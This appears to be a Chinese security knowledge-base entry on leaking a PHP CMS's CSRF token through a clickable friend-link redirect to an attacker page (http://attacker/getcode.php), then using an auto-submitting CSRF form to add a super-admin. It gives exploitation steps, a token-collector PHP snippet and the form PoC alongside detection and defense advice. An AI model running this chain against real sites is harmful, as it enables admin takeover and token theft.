---
id: web-generic-csrf-token-url-leak-admin-link-click-add-admin
title: 后台友链跳转 URL 携带当前会话 CSRF token：前台申请友链把攻击者收集页送进后台，管理员点击即泄露 token（登录期内长期有效），再用它构造 CSRF 表单提交添加管理员接口
type: scenario
domain: web
path: web/generic/csrf
technique: csrf-token-leak-via-admin-clickable-link-redirect-to-add-admin
tags:
- web
- csrf
- token-leak
- admin
- privilege-escalation
- cms
- php
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1498
  verified_at: '2026-12-22T01:46:49+08:00'
  notes: 已对照原文与8张截图核对：前台申请友情链接提交攻击者的收集页→管理员后台友链审核点击跳转，URL 携带 CSRF 随机串(截图输出 1ss7Nk)→该串登录期内长期有效→Burp 生成 CSRF 表单提交后台添加管理员接口(info[...] 字段与 roleid=1、token 字段截图打码)→后台管理员列表新增超级管理员。已移除原文截图打码处无法确认的具体 token 字段名与收集页参数名，改为泛化表述并同步 staging title。未复现 PoC。
url: /docs/web/generic/csrf/web-generic-csrf-token-url-leak-admin-link-click-add-admin/
draft: false
kb_aliases:
- 友情链接跳转泄露 CSRF token
- 管理员点击链接泄露 token
- CSRF token 长期有效复用
- CSRF 添加管理员
- 前台友链申请打后台 admin
---

## 一句话结论

某开源 PHP 框架的后台「友情链接管理」在跳转到站点链接时，会把当前登录会话的 CSRF token 拼在跳转 URL 上：攻击者只需在前台「申请友情链接」提交指向自己服务器的网址，管理员在后台审核时点开该链接，token 就被带到攻击者页面（且一次登录内长期有效）；攻击者再用这个 token 构造「添加管理员」的 CSRF 表单，并按同样方式让管理员浏览器访问提交，即可在其会话中静默新增超级管理员，后台失守。

## 原理

- **token 进 URL**：后台友情链接管理页给每条链接提供可点击的跳转（悬停显示“前往网站”）；点击后页面发生跳转，且跳转 URL 里附带一串随机字符串——原文确认“正是该系统为了防止 CSRF 所添加的随机字符串”，即该系统的 CSRF 校验凭证被放进 URL（原文截图中该字段名打码）。
- **前台申请 → 后台审核**：系统前台开放「申请友情链接」（链接类型 / 所属分类 / 网站名称 / 网站地址）；申请会进入后台待审列表。管理员审核时自然会点链接“前往网站”，浏览器就带着 token 跳到攻击者控制的 `http://attacker/getcode.php?<token>`；攻击者服务器的访问日志（或页面本身的回显）即可拿到 token。
- **token 会话期有效**：原文实测该字符串“在一次登陆成功之后一直有效”，不是一次一换——拿到后可在管理员本次登录会话内反复用于任意需要 token 的接口。
- **CSRF 添加管理员**：拿 token 后，对后台「添加管理员」请求用 Burp 生成 CSRF PoC：表单字段有 `info[username]`、`info[password]`、`info[pwdconfirm]`、`info[email]`、`info[realname]`、`info[roleid]=1`、`info[admin_manage][code]`（原表单自带）以及那个被偷的 CSRF token 字段（截图中值 `1ss7Nk`）。把 token 填成泄露值、其余按攻击者意愿填写，再“模仿提交友情链接的方式”让已登录管理员访问该页面自动提交，后台管理员列表就出现新加的超级管理员账号。
- **为什么成立**：站方只做了“请求里必须带有 token”的单层校验，却通过可点击外链把 token 外带；token 又与会话绑定、长期有效且不绑定具体动作，等于把 CSRF 防护凭据直接交给攻击者。

## 触发条件

- 目标为该开源 PHP 框架（原文未具名）搭建的站点：后台有友情链接管理（链接可点击跳转，跳转 URL 附带 CSRF token）。
- 前台有「申请友情链接」入口且提交的链接会进入后台待管理员审核/点击。
- 管理员在登录后台的浏览器中查看并点击该链接。
- 后台「添加管理员」接口只校验 CSRF token（无二次验证），且 token 在登录会话内长期有效。

## 利用步骤

1. 在攻击者服务器放收集页（如 `getcode.php`），把 GET 参数回显或写日志（原文用 `<?php echo $_GET[...]; ?>` 回显验证）。
2. 前台「申请友情链接」提交：网站名称任意，网站地址填 `http://attacker/getcode.php`（可预置参数名）。
3. 等管理员在后台审核时点击该链接；从收集页/访问日志得到 token（原文为 `1ss7Nk`）。
4. 用 Burp 对后台「添加管理员」请求生成 CSRF HTML（或手写自动提交表单），把 CSRF token 字段改成泄露的 token，账号密码邮箱 roleid=1 等填攻击者值。
5. 再次以友情链接申请的方式把该 CSRF 页面的地址送进后台，管理员点击→页面自动提交→管理员列表新增一个超级管理员（原文结果：测试管理 / 超级管理员）。
6. 用新管理员登录后台，继续其它后台 getshell 点（原文称该系统后台 getshell 点较多）。

## PoC

```php
<?php // 攻击者服务器收集页 getcode.php：回显收到的 token（原文 $_GET 参数名打码）
echo $_GET['<参数名>'];
```

```html
<!-- Burp 生成的 CSRF PoC（字段按原文截图：info[username] 等；token 字段值填泄露值） -->
<form action="http://<target>/<后台添加管理员接口>" method="POST">
  <input type="hidden" name="info[username]" value="<新管理员账号>" />
  <input type="hidden" name="info[password]" value="<密码>" />
  <input type="hidden" name="info[pwdconfirm]" value="<密码>" />
  <input type="hidden" name="info[email]" value="<邮箱>" />
  <input type="hidden" name="info[realname]" value="<姓名>" />
  <input type="hidden" name="info[roleid]" value="1" />
  <input type="hidden" name="info[admin_manage][code]" value="<原表单该字段值>" />
  <input type="hidden" name="<CSRF token 字段（截图打码，值 1ss7Nk）>" value="<泄露的 token>" />
</form>
<script>document.forms[0].submit()</script>
```

原文未给完整 HTTP 请求和页面路径（系统与 token 字段名在截图中打码），以上按正文与截图整理。

## 变体与关联

- **其它 token 进 URL/Referer 的泄露**：对照 [[web-generic-auth-password-reset-referer-token-leak]]（重置链接经 Referer 泄到第三方）、[[web-generic-xs-leaks-anchor-ping-attribute-url-leak]]（`ping` 属性带出含 token 的 URL）。
- **token 可复用/未绑定**：同 [[web-generic-csrf-token-not-bound-to-session-cross-account-reuse]] 的“token 不绑定会话/动作”本质；同源 XSS 读 token 的绕过见 [[web-generic-csrf-xss-same-origin-token-iframe-bypass]]。
- **无 token 的后台加管理员 CSRF**：[[web-generic-csrf-zzcms-adminadd-add-admin-no-token]]、[[web-generic-csrf-xyhcms-auth-adduser-no-token-admin-create]]、[[web-generic-csrf-jtbc-admin-manage-add-without-token]]（这些站连 token 都不校验，比本链更省事）。
- **投递载体变体**：凡是能让已登录管理员点到攻击者页面或被后台收录的入口（友链、举报、客服、私信）都可以做“送链”这一步。

## 检测与防御

- **检测**：后台友情链接管理/审核页出现指向外域（尤其带查询串）的链接且管理员有点击记录；跳转后紧跟出现外域请求，URL 中带长随机串（token 出现在 `Location`/URL/Referer）；后台「添加管理员」请求的 token 与常规来源不符；短时间新增管理员账号。
- **防御**：CSRF token 不得出现在 URL/Referer（只放请求体或请求头）；token 一次性或短时效并绑定具体动作与会话；后台添加管理员增加二次校验（重输密码/邮箱验证）；对外链统一使用 `rel="noreferrer noopener"`、中转跳转页并警示外链；审核外链时禁止直接可点击（渲染为纯文本）。
